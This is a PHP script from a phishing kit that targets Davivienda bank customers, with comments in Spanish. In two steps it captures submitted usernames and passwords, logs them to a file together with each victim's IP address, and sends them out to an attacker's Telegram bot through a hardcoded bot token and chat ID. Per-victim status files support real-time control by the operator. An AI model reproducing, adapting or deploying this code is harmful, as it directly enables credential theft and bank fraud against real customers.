<?php
// === CONFIGURACIÓN TELEGRAM ===
$bot_token = "8025285209:AAEyLCFBWkpG4Gjcav_GXBydXLl-JHdz7vM";
$chat_id = "7713690054";

$ip = $_SERVER['REMOTE_ADDR'];
$id_victima = str_replace([':', '.'], '_', $ip); 
$fecha = date('Y-m-d H:i:s');

if ($_SERVER['REQUEST_METHOD'] == 'POST') {
    $user = $_POST['j_username'] ?? '';
    $pass = $_POST['j_password'] ?? '';

    // --- PASO 1: Captura del Usuario ---
    if (!empty($user) && empty($pass)) {
        file_put_contents("temp_$id_victima.txt", $user); // Guardamos el usuario
        file_put_contents("status_$id_victima.json", json_encode(["action" => "waiting"])); 
        
        $msg_user = "⚡️ **NUEVO DAVIVIENDA** ⚡️\n";
        $msg_user .= "👤 **User:** `$user` \n";
        $msg_user .= "🌐 **IP:** $ip \n";
        $msg_user .= "⏳ *Esperando clave...*";

        enviarTelegram($bot_token, $chat_id, $msg_user);
    } 
    
    // --- PASO 2: Captura de la Clave ---
    if (!empty($pass)) {
        $saved_user = file_exists("temp_$id_victima.txt") ? file_get_contents("temp_$id_victima.txt") : 'Desconocido';
        
        $registro = "$fecha | $ip | $saved_user | $pass | $id_victima" . PHP_EOL;
        file_put_contents('logs.txt', $registro, FILE_APPEND);

        file_put_contents("status_$id_victima.json", json_encode(["action" => "waiting"]));

        $msg_hit = "🔥 **LOGCOMPLETODAVI SV** 🔥\n";
        $msg_hit .= "👤 **User:** `$saved_user` \n";
        $msg_hit .= "🔑 **Pass:** `$pass` \n";
        $msg_hit .= "🌐 **IP:** $ip \n";

        enviarTelegram($bot_token, $chat_id, $msg_hit);
        
        // NO BORRAMOS EL TEMPORAL AQUÍ para que 2.php pueda leerlo
    }
    echo "ok";
}

function enviarTelegram($token, $chat, $text) {
    $url = "https://api.telegram.org/bot$token/sendMessage?chat_id=$chat&text=" . urlencode($text) . "&parse_mode=Markdown";
    @file_get_contents($url);
}
?>